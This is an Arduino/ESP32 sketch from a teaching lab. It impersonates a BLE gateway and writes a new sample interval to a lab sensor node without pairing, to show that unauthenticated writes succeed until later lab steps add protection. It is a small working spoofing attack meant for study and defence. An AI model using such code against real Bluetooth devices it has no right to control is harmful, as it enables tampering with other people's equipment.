// ============================================================================
// Lab 8a — attack A3: attacker.ino on board B. Pretends to be the gateway.
// arduino-esp32 core 2.0.17 (Bluedroid). Board: ESP32S3 Dev Module.
//
// It connects to NODE-07 and writes 01 00 (1 s) to Sample interval, with NO
// pairing. In 8a the node obeys -> A3 works. Run it again after 8b and 8c:
// then the write must be refused.
//
// Before running: close the normal gateway (unplug board B's USB from the
// STM32 side is not needed - just flash THIS sketch onto board B instead of
// the gateway sketch). The node must be advertising (not connected to the
// real gateway), so power the real gateway off first.
// ============================================================================
#include <BLEDevice.h>
#include <BLEClient.h>

#define NODE_MAC      "90:70:69:35:31:fd"     // board A's MAC
#define UUID_CTRL_SVC "e9f85c90-b640-404b-b55d-9cc28574de4f"
#define UUID_INTERVAL "6f713e98-229e-48ba-80d4-2e0a8dff5322"

void setup() {
  Serial.begin(115200);
  delay(500);
  Serial.println("ATTACKER: pretending to be the gateway");

  BLEDevice::init("ATTACKER");
  BLEClient *c = BLEDevice::createClient();

  Serial.printf("connecting to %s ...\n", NODE_MAC);
  if (!c->connect(BLEAddress(NODE_MAC))) {
    Serial.println("connect failed - is the node advertising? (turn the real gateway off)");
    return;
  }
  Serial.println("connected (no pairing asked)");

  BLERemoteService *svc = c->getService(BLEUUID(UUID_CTRL_SVC));
  if (!svc) { Serial.println("Node Control service not found"); return; }
  BLERemoteCharacteristic *ch = svc->getCharacteristic(BLEUUID(UUID_INTERVAL));
  if (!ch) { Serial.println("Sample interval characteristic not found"); return; }

  uint8_t v[2] = { 0x01, 0x00 };               // 1 s, low byte first
  ch->writeValue(v, 2, true);                  // write WITH response: shows refusals
  Serial.println("WRITE 01 00 sent -> check the node's console: interval should be 1 s");
  Serial.println("If 8b/8c is on, this write is refused (insufficient authentication).");
}

void loop() {}
